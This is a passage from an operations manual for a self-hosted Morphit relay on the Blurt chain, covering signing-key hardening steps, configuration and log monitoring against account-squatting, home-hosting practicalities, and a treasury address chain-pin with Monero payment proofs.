within minutes instead of days.

This is observability, not prevention — but on a fresh
production relay where traffic patterns aren't yet baselined,
the asymmetric value of catching a compromise EARLY is huge.
After 4-6 weeks of legitimate-pattern data, the human-eye
oversight stops scaling and you turn it off (or keep it
filtered to anomalies only).

**What it costs.**

- Code: a `postBroadcastAlert(op)` hook in the relay's broadcast
  path.  Wire to the matrix-bot send API.
- Operator attention: ~30 DMs per day from a tester-scale
  relay; check them at coffee, lunch, end of day.  Use a
  dedicated Matrix room so they don't drown other DMs.
- After-baseline tuning: filter to only transfers above $1
  USD-equivalent, or only `account_create` ops, or
  only ops to recipients not in the operators table.

**When it makes sense.**  Days 0–42 of beta.  Disable (or
filter heavily) after that, once you trust the patterns.

**Source.**  `apps/relay/src/blurt/client.ts` (the relay's broadcast
methods — `broadcastTransfer`, `broadcastAccountCreate`, etc.) is the
natural site; add an `alertSink` next to the existing logging sinks.

#### 37.20.4 — In-app signer-policy fence

**Why it helps.**  Even if an attacker gets code-execution
inside the relay (e.g., via a malicious upstream npm dependency
breaking past the lockfile pin, or a 0-day in a runtime
dependency), they have to go through the relay's own signer
helper to broadcast — and that helper enforces business-logic
constraints regardless of caller.  The fence rejects:

1. **Transfer recipient not in `operators` table AND not a
   freshly-created signup account.**  The relay legitimately
   transfers BLURT only to users it serves (welcome bonus,
   dust refills) and brand-new signups.  An attacker
   transferring to a fresh attacker-controlled account would
   fail (b)'s monotonicity gate.
2. **Per-recipient 24h cumulative cap.**  No single recipient
   can drain more than $X per day.  Configurable per operator.
3. **Global per-minute transfer rate ceiling.**  N transfers
   per minute max; an attacker trying to burst-drain hits this
   wall.
4. **`account_create` only when ALTCHA + invite-HMAC
   re-verify at sign time.**  Closes a race where the
   anti-bot evidence was valid at request-time but the actual
   sign happens later; the signer re-checks.

This is the natural home for the spending-limit logic
discussed kill-switch territory — extended from
"refuse everything" to "refuse anything outside policy."

**What it costs.**

- Code: a new module living alongside the existing
  `apps/relay/src/policy/killSwitch.ts` — call it whatever you
  like (the obvious name is "signerPolicy" but that's a
  bikeshed choice).  ~150–300 lines including smoke coverage.
- Configuration: 4–6 new env vars (`MORPHIT_RELAY_DAILY_RECIPIENT_CAP_USD`,
  `MORPHIT_RELAY_GLOBAL_TPM_CEILING`, etc.).
- Operational tuning: the first week, you'll watch alerts (37.20.3)
  for false-positive policy rejections and tighten/loosen as needed.

**When it makes sense.**  Best paired with 37.20.5 (air-gapped
signer); the policy fence and the signing primitive belong
next to each other.  If 37.20.5 is in your plan, do them
together.  If not, do this alone — still meaningfully reduces
attacker leverage.

#### 37.20.5 — Air-gapped signer process

**Why it helps.**  Today, the active key is decrypted into the
SAME process that handles HTTP requests, talks to Postgres,
runs npm dependencies, parses JSON from chain RPC, etc.  Any
remote-code-execution vector in that process gives the attacker
the key in memory.

Air-gapped-signer means moving signing into a separate process,
running as a separate Unix user, with no network egress, that
talks to the relay over a Unix-domain socket.  The relay sends:
`{"op": "transfer", "to": "alice", "amount": "5.000 BLURT"}`.
The signer (a) re-validates the request against the §37.20.4
policy fence, (b) signs with the active key in its OWN process
memory, (c) returns the signed bytes back over the socket.

Compromise of the relay process now means:
- ✗ No filesystem access to the key envelope (signer's user
  owns the file, mode 0400)
- ✗ No memory access to the decrypted key (separate process,
  different ASLR layout, different cgroup, denied `ptrace`)
- ✓ An RPC interface to the signer — but that interface is
  exactly the §37.20.4 policy fence

The signer process is tiny, audited, deliberately
feature-frozen.  The relay process is allowed to evolve
rapidly; the signer is treated as cryptographic infrastructure.

**What it costs.**

- Code: ~500–800 lines for a minimal signer + socket protocol.
  Could be Rust, Go, or Node.js — whichever the team is most
  comfortable security-auditing.  Rust gets you memory-safety
  guarantees the JS process doesn't have.
- Deployment: a second systemd unit (`morphit-relay-signer.service`),
  a separate Unix user (`morphit-relay-signer`), a Unix socket
  with restrictive permissions, an AppArmor profile
  specifically for the signer that denies network egress
  entirely.
- Operational change: minimal once deployed.  The relay would no
  longer hold the passphrase or the key at all (the signer does);
  only the signer would unlock at start.  Decouples the two
  lifecycles.

**When it makes sense.**  After 37.20.1–37.20.4 are in place
and stable.  This is the largest architectural change in the
ladder; it should be a deliberate sprint, not a side project.
Target it for around the first quarterly maintenance window.

#### 37.20.6 — Quarterly active-key rotation

**Why it helps.**  Even with all the layers above, a
sufficiently determined attacker who somehow extracts the
active key could sit on it indefinitely, waiting for a
high-value window.  Rotating the key on a calendar bounds the
window: any silent compromise has a 90-day shelf life.

§3 already documents the rotation procedure (owner key signs
the new active-authority on chain; the old active becomes
useless the moment the chain confirms).  This subsection just
says: **make it a scheduled discipline, not a reactive one.**

**What it costs.**

- 30 minutes every 90 days.  Plus the ~10–15 minutes of
  one-time setup to put a calendar reminder somewhere visible
  (Matrix bot pings on the 1st of every 3rd month; cron job
  emails the operator; whatever fits your workflow).
- Owner-key handling for the actual rotation: must remain
  offline.  See §3 for the cold-signing flow.

**When it makes sense.**  Set the calendar reminder today.
First rotation: 90 days after relay first goes live.

#### 37.20.7 — YubiHSM 2 — hardware key isolation

**Why it helps.**  The endgame for hot-signing-key protection.
Replace the encrypted-envelope-on-disk model with a hardware
security module: the active key is generated INSIDE the YubiHSM
and physically cannot be extracted from it.  Every chain op
becomes an API call to the HSM ("here is a 32-byte hash;
please sign it with key handle 0x0042").  The HSM signs and
returns 65 bytes.  The relay never sees the key.

Even root on the box can't read the key.  Even physical
removal of the HSM doesn't yield the key — the HSM stores it
in tamper-resistant silicon and self-destructs the key
material on tamper detection.

YubiHSM 2 supports secp256k1 natively (Blurt's curve), which
not every HSM does.

**What it costs.**

- Hardware: ~$650 for YubiHSM 2.  Buy two — primary + backup
  with the same key material (HSM-to-HSM cloning via the
  audit-log mode).
- Code: ~200–400 lines.  Replace the in-process signer
  primitive (`sign(payload, wif)`) with a YubiHSM RPC call
  (`yubihsm.sign(payload, key_handle)`).  If §37.20.5
  air-gapped-signer is already in place, this slots into the
  signer process — the rest of the relay doesn't change.
- One-time provisioning: ~2 hours to set up the HSM, generate
  the key inside it, configure audit-log mode, mirror to the
  backup HSM.

**When it makes sense.**  When morphit.io has measurable
transaction volume and a real treasury balance that justifies
the capex.  Until then, 37.20.1 (cheap YubiKey for boot
unlock) + 37.20.5 (air-gapped signer) gets you 80% of the way
there for $45 + an afternoon.

#### 37.20.8 — Native Blurt 2-of-2 multi-auth with cold cosigner

**Why it helps.**  Blurt accounts support weighted multi-key
authorities natively.  Set the relay account's active
authority to weight-1 + weight-1, threshold 2: a key on the
relay box (weight 1) AND a key held offline by the operator
(weight 1).  Every broadcast requires BOTH signatures.

Even total compromise of the hot key + the YubiHSM cannot
move funds: the chain rejects single-signature broadcasts on
this account.  The attacker must also compromise the
operator's offline key, which is a different threat model
entirely (physical access to the operator).

**What it costs.**

- Operational: every broadcast must be cosigned offline.  The
  natural pattern is batch-signing: the relay queues ops; the
  operator goes online every 6 hours, reviews the queue,
  cosigns valid ops, and lets the relay broadcast the
  fully-signed bytes.
- That 6-hour batch-sign cadence is fundamentally incompatible
  with on-demand free signups (which expect an account_create within
  seconds).  Compatibility options: (a) accept a 6-hour SLA
  on signups, which is awful UX; (b) split the account
  topology so a fast-cycle "signup mint" key is single-sig
  on the relay while a slow-cycle "operator payout" key is
  2-of-2; (c) skip this layer entirely.
- Code: minimal once the multi-auth payload format is
  understood; chain-side support is in place.

**When it makes sense.**  Only if you accept a 6-hour-batch
signup SLA (option b above) or if signup account_create ops have been
delegated to a separate key with its own narrow authority.
Probably skip for v1.0; revisit if a real compromise event
forces the question.

---

### 37.20 — summary table

| # | Item | Cost | Value | When |
|---|---|---|---|---|
| 37.20.1 | YubiKey challenge-response boot passphrase | $45 + 1 hr | High — defeats unattended remote reboot | Now |
| 37.20.2 | `mlock` + `MADV_DONTDUMP` on key buffer | Afternoon | Medium — closes swap + coredump gaps | Now |
| 37.20.3 | Out-of-band signature alerts | 1 day + ops attention | High during beta-1 | Days 0–42 |
| 37.20.4 | In-app signer-policy fence | Week + smoke coverage | High — bounds blast radius | Before/with 37.20.5 |
| 37.20.5 | Air-gapped signer process | Sprint | Very high — isolates key from main process | First quarterly window |
| 37.20.6 | Quarterly active-key rotation | 30 min/90 days | High — bounds silent-compromise window | Calendar from launch day |
| 37.20.7 | YubiHSM 2 — hardware key isolation | $650 + sprint | Maximum — key never extractable | When volume justifies capex |
| 37.20.8 | Native Blurt 2-of-2 multi-auth | Operational complexity | Maximum — but breaks on-demand signups | Probably skip for v1.0 |

The natural sequencing:

- **Week 1 of beta:** 37.20.1 (YubiKey passphrase), 37.20.2
  (`mlock`), 37.20.3 (alerts), 37.20.6 (calendar reminder).
- **Weeks 2–6:** 37.20.4 + 37.20.5 together (policy fence and
  air-gapped signer; they belong next to each other).
- **Quarterly:** 37.20.6 (rotation) fires automatically from
  the calendar reminder.
- **When morphit.io has real volume:** 37.20.7 (YubiHSM 2)
  slots into the air-gapped signer.
- **Probably never (or only after an incident):** 37.20.8.

Don't try to do all of these at once.  Each is a layer; each
needs its own verification step (which is why every subsection
above declared what success looks like).  Layering hardening
without verification at each step compounds risk rather than
reducing it — see §37.19 preamble.


## 38. Diamond-hardened squatter defense — operator playbook

Squatter-driven account creation is the **single largest financial risk** to a Morphit relay. Every successful squatter signup costs the relay ~100 BLURT (the chain's account-creation fee) regardless of who's behind it. An attacker burning $1/day on a residential proxy + automated PoW solver could in theory consume the entire daily ceiling of the relay's runway.

This section is the tactical guide for an operator who wants their relay locked down as tightly as possible against squatters specifically. It complements §18 (which is the reference doc for the layered defense stack) by walking through what to configure, what to monitor, and what to do when you suspect an attack.

### 38.1 Set strict defaults for every squatter-relevant knob

Put these in `/etc/morphit/relay.env` on the relay's server (replacing any line that sets the same variable), then `sudo systemctl restart morphit-relay`. Not in a systemd `Environment=` line: the relay reads `/etc/morphit/relay.env` after systemd sets the environment, so a value the file sets (the installer sets the signup ceiling there) wins.

```ini
# Layer 2 — global daily ceiling.  50 is the default; lower is
# tighter.  For a small instance starting out, 25 is a sensible
# tighter posture.
MORPHIT_RELAY_SIGNUP_DAILY_CEILING=25

# Layer 3 — per-IP spacing.  60 minutes (default) lets a real
# user retry-after-failure but bounds an attacker on one IP to
# 24 signups per day even if they bypass everything else.
MORPHIT_RELAY_CREATE_SPACING_MINUTES=60

# Layer 5 — Altcha proof-of-work trigger.  Default 3 = first
# two attempts frictionless.  Drop to 2 to cap real-user
# friction at "1 invisible 1s PoW for the third+ attempt"
# while making attackers pay PoW from the second invite onward.
MORPHIT_RELAY_ALTCHA_TRIGGER_COUNT=2

# Layer 7 — high-value name policy.  STRICT.  This is the
# whole point of Layer 7 — moderate or off mode here negates
# the protection.
MORPHIT_RELAY_HIGHVALUE_NAME_POLICY=strict

# Layer 7 short-name threshold.  4 is default.  Lower to 3 if
# you want to allow 4-char names (some operators may want this
# for branding).  Higher (5+) blocks more — at the cost of
# shutting out users with legitimately short preferred names.
MORPHIT_RELAY_HIGHVALUE_SHORT_NAME_THRESHOLD=4

# Layer 8 — sequential pattern detector.  Enable.
MORPHIT_RELAY_SEQUENTIAL_DETECTOR_ENABLED=true

# Layer 8 — block on the THIRD sequential signup (default).
# Lower to 1 to block on the SECOND if you've seen any
# sequential signups in the last 24 hours.
MORPHIT_RELAY_SEQUENTIAL_THRESHOLD=2

# Layer 8 — rolling window.  Default 1 hour.  Longer (e.g.
# 86_400_000 = 24h) catches slow attackers who pace signups
# beyond an hour.  Tradeoff: more memory + more false-positive
# risk on legitimate batch workflows.
MORPHIT_RELAY_SEQUENTIAL_WINDOW_MS=3600000
```

Restart the relay:

```sh
sudo systemctl daemon-reload
sudo systemctl restart morphit-relay.service

# Verify the boot log shows your settings took effect:
journalctl -u morphit-relay.service --since "1 minute ago" \
  | grep -E 'highvalue|sequential|loaded'
```

### 38.2 Monitor what's getting blocked

The relay logs structured events for every Layer 7 and Layer 8 rejection. Watch them:

```sh
# Live tail — useful during incident response
journalctl -u morphit-relay.service -f \
  | grep -E 'highvalue_name_rejected|sequential_pattern_rejected'

# Last 24 hours — count by category
journalctl -u morphit-relay.service --since "24 hours ago" \
  | grep -oE 'classification":"[a-z_]+"' \
  | sort | uniq -c | sort -rn

# Last 24 hours — Layer 8 rejections by reason
journalctl -u morphit-relay.service --since "24 hours ago" \
  | grep sequential_pattern_rejected \
  | grep -oE 'reason":"[a-z_]+"' \
  | sort | uniq -c | sort -rn
```

Volume baseline for a healthy relay: **near zero** of either event type. A handful per week of `highvalue_name_rejected` is normal (curious users testing what's allowed). Anything above ~10/day is worth investigating.

### 38.3 The five attacker patterns to recognize

| Pattern | Signature | Defense |
|---|---|---|
| **Brand grab** | Single signup attempt for `nike` / `bitcoin` / `apple` from a fresh IP | Layer 7 `dictionary_brand` rejection |
| **Short-name farm** | Bursts of 3-char and 4-char names, varied prefixes, one IP | Layer 7 `short_name` rejection |
| **Sequential enumeration** | `acct001`, `acct002`, `acct003` — same /24, within hours | Layer 8 `sequential_numeric_suffix` rejection |
| **Distributed enumeration** | Same naming pattern but spread across many /24 buckets | Layer 7 catches each one if pattern matches; ceiling caps total |
| **Slow drip** | One signup per hour, varied long-prefix names, no obvious pattern | Daily ceiling caps it; LOW_BALANCE alert (Layer 6) raises the flag |

### 38.4 Periodic audit — review recent registrations

Schedule a weekly review. Look at your relay account on `blocks.blurtwallet.com` and inspect the last 50 `account_create` operations. Watch for:

- Names that look generic / patterns / brand-adjacent (e.g., `mybitcoin01`, `cryptotrader-fast`). These are squatter resale candidates that slipped past Layers 7-8 because they had long prefixes.
- Accounts with NO follow-up activity (no posts, no Morphit orders, no transfers). A real user creates an account TO USE it; squatters never log in.
- Sequential creation timestamps suspiciously close together.

If you see a pattern that's NOT being caught:

1. Add the specific names + close variants to `RESERVED_NAMES` in `apps/relay/src/policy/name.ts`. (Pre-launch this is a normal ad-hoc tightening; post-launch you'd issue a release.)
2. If they share a brand or dictionary signature, add to `DICTIONARY_BRANDS` or `COMMON_DICTIONARY` in `apps/relay/src/policy/highValueName.ts`.
3. Re-deploy and the next attempt at the pattern is blocked.

### 38.5 If you suspect an active attack

1. **Don't panic-flip the kill-switch yet.** Layers 7 + 8 may already be doing their job. Check the structured logs first (38.2 above). If the volume of `highvalue_name_rejected` and `sequential_pattern_rejected` spikes, the system is working correctly and the attacker is wasting their request budget.

2. **Check the operator-balance alert (§16).** If the relay's BLURT is draining despite the rejections, attempts ARE getting through. Most likely cause: the attacker is using long-prefix non-pattern names that pass Layer 7 + 8. In that case, drop to:

   ```ini
   # Tighten Layer 8 to block on the SECOND sequential signup
   MORPHIT_RELAY_SEQUENTIAL_THRESHOLD=1

   # Lower the ceiling to bound damage
   MORPHIT_RELAY_SIGNUP_DAILY_CEILING=10
   ```

   (in `/etc/morphit/relay.env`, then `sudo systemctl restart morphit-relay`; the day's signup count survives the restart)

3. **If you're STILL bleeding** — flip the kill-switch, on the relay's server:

   ```sh
   sudo touch /var/lib/morphit-relay/SIGNUPS_DISABLED
   ```

   No restart needed. Investigate. Don't re-enable (`sudo rm` the file) until you understand what changed.

4. **Refill BLURT only when needed.** Don't auto-top-up during an active attack — you're handing the attacker more ammunition. Wait until the kill-switch is on, attack subsides, then refill.

5. **Post-incident: tighten the dictionaries.** Add the actual names the attacker registered to `RESERVED_NAMES` and `DICTIONARY_BRANDS` so they can't be re-registered.

### 38.6 Network-layer defenses against squatters

Layer 7-8 defenses run AFTER an attacker reaches the relay. Network-layer defenses keep them away in the first place. In addition to §32 (BunkerWeb) and §34 (UFW + fail2ban), a squatter-paranoid operator can:

**a. Run the relay behind Tor / I2P only, with a clearnet mirror sitting in front.**  
Squatters typically don't route through anonymity networks because the latency disrupts their automation. A relay only reachable via Tor onion address has natural friction. The clearnet mirror (BunkerWeb terminating TLS, proxying to localhost relay) gives normal users a fast path; the Tor address gives privacy-conscious users a private path. The guided install sets up the Tor and I2P addresses (`RUN-A-MORPHIT-NODE.md` §6).

**b. Never block by country.** No Morphit instance turns visitors away by country, not even under attack: people behind national firewalls must be able to reach the instance they choose. Block the attacking addresses or networks ("Advanced WAF rule tuning", item 3).

BunkerWeb's ASN blocks, its blacklist plugin and a "require a `Referer:`" rule are deliberately not on this list. ASN blocks need the blacklist plugin (a reverse-DNS query for every visitor) and turn away VPN users; the referer rule is not a BunkerWeb setting at all (1.5.10 or 1.6), and Morphit's pages send no `Referer` anyway (`Referrer-Policy: no-referrer`). BunkerWeb's antibot challenge is site-wide and stays off (§32).

### 38.7 The "diamond-hardened" preset

If you want maximum squatter defense and accept the user-friction tradeoff, put this block into `/etc/morphit/relay.env` on the relay's server (replacing any line that sets the same variable), then `sudo systemctl restart morphit-relay`:

```ini
# === DIAMOND-HARDENED SQUATTER DEFENSE ===
# Documented in OPERATIONS.md §38.7.  Apply when squatter-
# defense is your primary concern and you accept moderately
# higher friction for real users.

# Layer 1 — kill-switch starts ON (signups enabled)
MORPHIT_RELAY_SIGNUP_ENABLED=true

# Layer 2 — tight daily ceiling
MORPHIT_RELAY_SIGNUP_DAILY_CEILING=20

# Layer 3 — 90 minutes between same-IP signups
MORPHIT_RELAY_CREATE_SPACING_MINUTES=90

# Layer 5 — PoW from the SECOND invite onward
MORPHIT_RELAY_ALTCHA_TRIGGER_COUNT=2
# 2x the default difficulty — ~2s on modern phone, ~4s on old
MORPHIT_RELAY_ALTCHA_MAXNUMBER=4000000

# Layer 7 — strict; 5-char minimum
MORPHIT_RELAY_HIGHVALUE_NAME_POLICY=strict
MORPHIT_RELAY_HIGHVALUE_SHORT_NAME_THRESHOLD=5

# Layer 8 — block on SECOND sequential, 24-hour window
MORPHIT_RELAY_SEQUENTIAL_DETECTOR_ENABLED=true
MORPHIT_RELAY_SEQUENTIAL_THRESHOLD=1
MORPHIT_RELAY_SEQUENTIAL_WINDOW_MS=86400000
MORPHIT_RELAY_SEQUENTIAL_MIN_PREFIX=3
```

The user-visible cost of this preset:

- 5-char minimum names (rejects 3 + 4-char preferred names some users want)
- Real users see Altcha PoW from their second attempt
- 90-minute lockout if a user fails their first signup attempt
- 20 max signups per day (caps growth — tighten OFF as your instance proves stable)

If your goal is "absolute minimum BLURT loss, accept user friction," this is the configuration. Watch the rejection logs (§38.2) to make sure you're not accidentally blocking a flood of legitimate users; if you are, dial back §38.1 instead.

---

## 39. Operating a home-hosted instance — concerns specific to running on residential internet

This section is the operator-grade reference for issues that come up only when your Morphit instance is running on a residential internet connection (Pi or laptop in the operator's house, as opposed to a rented VPS).

The grandma-friendly setup walkthrough — CGNAT detection, DDNS hostname registration, port forwarding, fixed local IP, HTTPS — is in `docs/RUN-A-MORPHIT-NODE.md` §3 (the home-hosting section new operators read before §4). **§3 is the quick first-time setup; THIS section is the deeper ongoing-operations reference for after the box is online** (residential-WiFi Postgres binding, IPv6, energy cost, off-site backups, Tor fronting).

### 39.1 Uptime monitoring over a flaky home link

A residential internet connection has more outages and more ISP-driven hiccups than a datacenter VPS. Two changes from the standard monitoring posture (§16 covers the `/v1/health` alerts):

- **Don't alert on a single failed probe.** Configure your uptime monitor (UptimeRobot, BetterStack, self-hosted Uptime Kuma, etc.) to alert only after **3 consecutive failures with at least 2-minute spacing**. Cable / DSL / fiber transient drops of 30-90s are routine and don't represent a real outage.
- **Probe from multiple geographic regions.** If you only probe from one location and that probe shares a backbone with your home ISP, you'll see false outages during peering disputes. Most monitoring services let you pick 2-4 probe locations for free; pick ones in different continents.

### 39.2 Restarting after power loss

Cover all three legs of the restart story:

- **The hardware** — BIOS / UEFI "AC Power Recovery" set to "Power On" or "Last State" (laptop), or default Pi auto-boot. Set this when you first provision the machine so it comes back up after a power blip.
- **The OS services** — `systemctl is-enabled morphit-indexer morphit-relay morphit-backup.timer` should all return `enabled`. If any are `disabled`, run `systemctl enable` for them. Test annually by issuing `sudo reboot` and confirming everything comes back without manual intervention.
- **The encrypted-key passphrase** — your relay's active key is stored encrypted, and the relay unlocks it **automatically at boot** from a systemd host-bound sealed credential (`LoadCredentialEncrypted=relay_passphrase`, sealed at install into `/etc/morphit/relay_passphrase.cred`). There is **no stdin passphrase prompt and nothing to get stuck on** — a reboot from anywhere (a UPS dying mid-outage, a kernel-update reboot, a power blip) brings the relay back on its own with no human present. The credential is sealed to this host's systemd credential key (`--with-key=host`, not a TPM): the `.cred` file alone is useless elsewhere, but a full image of the disk unseals it, so use full-disk encryption if a stolen disk is in your threat model. The only time you re-supply the passphrase is if you migrate the keystore to *different* hardware, or wipe the host's systemd credential key (`/var/lib/systemd/`) — then re-run `sudo morphit-ops` to re-seal it. Confirm auto-recovery by testing `sudo reboot` annually per the leg above; the relay should come back and start signing with no interaction.

### 39.3 ISP terms of service

Most consumer ISPs technically prohibit "running servers" in their TOS, but enforcement is essentially never on real-world traffic — they care about open relays, port-25 spam abuse, and copyright-infringing torrent endpoints. A small Morphit instance handling normal user traffic is invisible to ISP enforcement. **Realistic risk: very low.** The two failure modes that have actually triggered ISP attention historically:

- **Sustained heavy upload bandwidth** (>50% of advertised cap, sustained over weeks). Morphit's bandwidth profile is bursty and small (a few KB per orderbook fetch, infrequent). Not a concern unless you have thousands of users.
- **Outbound spam reports.** This requires the relay's account to be compromised in a way that lets attackers send abusive ops, which is a security incident regardless of where you're hosted. Standard incident response (§7) applies.

If your ISP does send a TOS warning, the diplomatic response is "I'm running a personal cryptocurrency wallet — I can move it to a dedicated hosting provider if needed." Most ISP TOS teams accept this and don't escalate. The diplomatic-but-firmer response is "I'm running a small piece of software for my personal use and consuming less than 1% of my advertised bandwidth; please point me at the specific TOS clause you believe I'm violating." Most contact-center staff don't have an answer to that.

### 39.4 What if you move?

A home-hosted instance is tied to your physical address until you do something about it. When you move:

- **If you're moving to a new home WITH a non-CGNAT ISP**, the migration is straightforward: power down at the old address, transport the hardware, plug in at the new address, repeat the router port-forward setup from `RUN-A-MORPHIT-NODE.md §3` (the new router won't have your old rules), update DDNS (the script will pick up the new IP automatically within 5 minutes). Total downtime: a few hours during transport.
- **If you're moving to an apartment with CGNAT or a hotel for a month**, you can't host from there. Two options: (a) leave the hardware powered on at the old address temporarily if you have a friend/family at that address willing to host it for a few weeks, or (b) migrate to a VPS. To migrate: pick the VPS path in `RUN-A-MORPHIT-NODE.md §2`, set up the new VPS using §5–§9 of that guide, point your domain at the VPS's IP (the A-record step in §4), and decommission the home machine. Your operator account, your fees account, and your reputation all stay the same — **users see no change** because nothing about the service identity is tied to the IP.

### 39.5 Cleartext local Postgres traffic in a residential WiFi context

OPERATIONS.md §14 establishes that the indexer and relay listen on `127.0.0.1` only (loopback) and Postgres connections are loopback-only. **This is still correct for home hosting** — but home networks have a quirk worth flagging.

If your Pi or laptop is on a wired ethernet connection to your router, Postgres-on-loopback is exactly as private as on a VPS. **If it's on WiFi**, the situation is the same as long as Postgres is bound to `127.0.0.1` (which is the default per `RUN-A-MORPHIT-NODE.md §5`'s setup) — WiFi doesn't change anything because the loopback interface doesn't traverse WiFi.

The risk only emerges if you accidentally bind Postgres to `0.0.0.0`. Verify periodically:

```
ss -tlnp | grep 5432
# Expected: 127.0.0.1:5432 only
# DANGER:   0.0.0.0:5432 or *:5432 (then any device on your home WiFi can connect)
```

A misconfigured Postgres on WiFi exposes it to every guest device on your network — including the smart TV that has a known CVE you didn't patch. Loopback-only is the right binding.

### 39.6 IPv6 considerations

Many residential ISPs are IPv6-by-default now. Two quick checks:

- **Does your home have a public IPv6 prefix?** Run `ip -6 addr show` on the Morphit machine; look for an address in `2000::/3` range (i.e., starts with a 2 or 3). If yes, you have IPv6.
- **Does your registrar's dynamic-DNS update URL support IPv6?** Many do — append the provider's IPv6 field to the update URL (often something like `&ipv6=$(curl -s6 ifconfig.co)` alongside the `{ip}` IPv4 field). Check your registrar's dynamic-DNS documentation for the exact parameter.

If you have IPv6 and want to publish AAAA records alongside your CNAME, add an `AAAA` record at `@` and `www` pointing at your machine's GUA address. Modern browsers prefer IPv6 when available, which can improve user experience for IPv6-enabled visitors and reduce the load on your IPv4 NAT.

Most home operators leave IPv6 disabled at the router level and run IPv4-only — that's also fine. The home-setup walkthrough in `RUN-A-MORPHIT-NODE.md §3` works either way.

### 39.7 Energy-cost monitoring

Optional — but if you're tracking the cost of running your home node:

- **Pi 4** drawing ~5W at idle, ~6W under typical Morphit load. At US average $0.16/kWh, that's `5W × 24h × 365d × 0.001 × 0.16 = $7.01/year`.
- **Old laptop** (10-15 years old) drawing ~20W at idle, ~25W under load. `25 × 24 × 365 × 0.001 × 0.16 = $35.06/year`.
- **Old desktop** (10-15 years old) drawing ~50W idle, ~80W under load. `80 × 24 × 365 × 0.001 × 0.16 = $112.20/year` — at this point, the VPS path is cheaper.

A $20 plug-in power meter (Kill-A-Watt or equivalent) gives you the actual number for your hardware. Worth doing once.

### 39.8 Backups — the off-site copy is mandatory for home operators

OPERATIONS.md §31 documents the daily local Postgres backup (`/home/morphit/backups/`). For home hosters specifically, **the off-site backup is mandatory, not optional**. The reason is the threat model: a VPS operator who loses the local backup still has the VPS provider's snapshot of the disk. A home operator who loses the local backup to a fire / flood / theft has lost everything.

The recommended off-site backup pattern:

- **Free option (S3-compatible bucket)**: `rclone` to a Backblaze B2 bucket (10 GB free, $0.005/GB/month after; a Morphit DB compresses to under 1 GB). Daily upload added as a step at the end of the systemd backup unit.
- **Privacy-preserving option (encrypted off-site)**: `rclone` with `crypt` backend pointed at the same B2 bucket. The bucket sees only encrypted blobs.
- **Self-hosted option (offsite friend/family)**: rsync over ssh to a relative's NAS or another Pi at a different physical address. Tradeoff: free, but the friend's setup has to stay running too.

Whatever you pick: **test the restore at least once a quarter.** Untested backups have a catastrophic-failure rate; tested ones don't. The procedure is in OPERATIONS.md §31 ("Quarterly restore drill").

### 39.9 Network-level privacy considerations specific to home hosting

A home-hosted Morphit instance leaks **your home's public IP address to every user who connects**. Most users don't care, but for an operator with a public-facing role under their real name, this can be a low-grade privacy concern. Mitigations:

- **Front the instance with a Tor onion service** (the guided install sets one up; `RUN-A-MORPHIT-NODE.md` §6). Users who care can connect via the onion address; the home IP is only revealed to clearnet users. But while the same box also serves the clearnet site, the two are linked: the clearnet site advertises its onion (`Onion-Location`), and both carry the same operator account. A once-clearnet identity cannot become anonymous later — for that you need a tor-only node with fresh onion and I2P keys and a new operator account.
- **Move to a VPS.** The VPS provider sees your home IP (because that's where you SSH in from), but users see only the VPS IP. This is the path most operators take when home-hosting visibility becomes a concern.

Whichever you pick, it doesn't have to be permanent. The ability to migrate without disrupting users is the whole point of the federated, no-user-data model.

## 40. Treasury chain-pin + XMR per-payment proofs — broadcasting and verifying

This section is the operator-facing reference for **the
canonical Morphit operator** (currently `@morphit`) to
broadcast and rotate the treasury chain-pin shipped in Part
106 (2026-05-10), corrected (privacy fix —
view key removed from chain-pinned data), and structurally
improved in later+ (per-payment verification — no view key
required by any indexer). **v1.20.0 correction:** the later+
`tx_proof` (OutProof) input never worked against the explorers;
since v1.20.0 an XMR fee is proven with the payment's transaction
key (§40.13).

If you are a **community operator** running your own
Morphit instance, skip to §40.7.  later+ removed the
previous three-options dilemma: every operator can now
verify XMR fees independently, no shared secret needed.

### 40.1 What the chain-pin does and why it exists

Pre-Part-106, every operator's indexer trusted its own
`MORPHIT_INDEXER_BTC_FEE_ADDRESS` /
`MORPHIT_INDEXER_XMR_FEE_ADDRESS` env vars as gospel.  A
hostile fork could silently change those env vars to a
hostile address and divert all BTC/XMR fees from users on
that instance.  ADR-0011's 2026-05-09 amendment said
"BTC/XMR fees: 100% to treasury (`@morphit-fees`)" — the
**policy** — but **no code enforced the addresses
themselves**.

A later change closes that gap by extending the existing signed
`morphit_release_v1` op (already authenticated by the
`@morphit` posting key via the trust anchor pinned in
`apps/web/src/lib/net/config.ts`) with an optional
`treasury` block containing BTC/XMR addresses + amounts.
Every federated indexer prefers the chain-pinned canonical
over its own env-var fallback.  The frontend reads the
same chain-pinned addresses and renders them with copy +
QR + chain-pinned badge.

Since v1.20.0 the BTC block may also carry `xpub` (the treasury
account public key); see §40.12. It only ever holds a PUBLIC key.
Since v1.20.0 the XMR block may also carry `primary_address` (the
treasury wallet's main address); see §40.13.

### 40.2 Three priorities: how later+ realizes them

Morphit's three priorities, in order:

1. **Privacy & anonymity** for users.
2. **Decentralization** — no central authority, no
   chokepoints, every instance fully sovereign.
3. **Grandma-friendly UI/UX** — usable by people who
   have never used crypto.

Pre-Part-108++, XMR verification required the operator
to hold the treasury wallet's private view key in env on
their box.  Even with the fix (key never on chain),
this still meant **only canonical morphit.io** could
verify XMR fees — community operators inheriting
canonical's chain-pinned address had no view key, so
they faced a three-options dilemma:

- (a) Trust canonical's federated verdict — needed a
  federation-trust path that didn't exist.
- (b) Run their own treasury wallet — deviates from
  canonical, visible in federation.
- (c) Disable XMR fees — cleanest but reduces user
  options.

That dilemma violated priority #2: every community
operator was effectively dependent on canonical
morphit.io's existence and willingness to verify XMR.
Federation tolerates instances disappearing — but only
for the chains an instance can verify locally.  XMR
broke that.

**later+ resolves it** with Monero's standard
per-payment proof mechanism.  The user generates a
proof from their own wallet after paying; any indexer
verifies the proof against the txid + treasury address
using a public Monero block explorer (or a local
`monerod` for maximum independence).  Properties:

- **Privacy:** since v1.20.0 the user supplies the
  payment's transaction key, published with the order op
  (§40.13). It proves that fee output and cannot spend;
  someone who also knows the payer's own wallet address
  can use it to find that payment's change output, so pay
  the fee from an address you have not shared, or in BLURT.
  Indexers hold nothing.
- **Decentralization:** every indexer verifies every
  payment independently using public information.  No
  shared secret, no central instance.  Canonical
  morphit.io is one indexer among many.
- **Grandma-friendliness:** trade-off — the user must
  copy the payment's tx key from their wallet (one extra
  step vs. just pasting a txid; §40.13 lists where each
  wallet shows it).  Mitigated by inline
  per-wallet instructions (CLI / GUI / Cake / Feather)
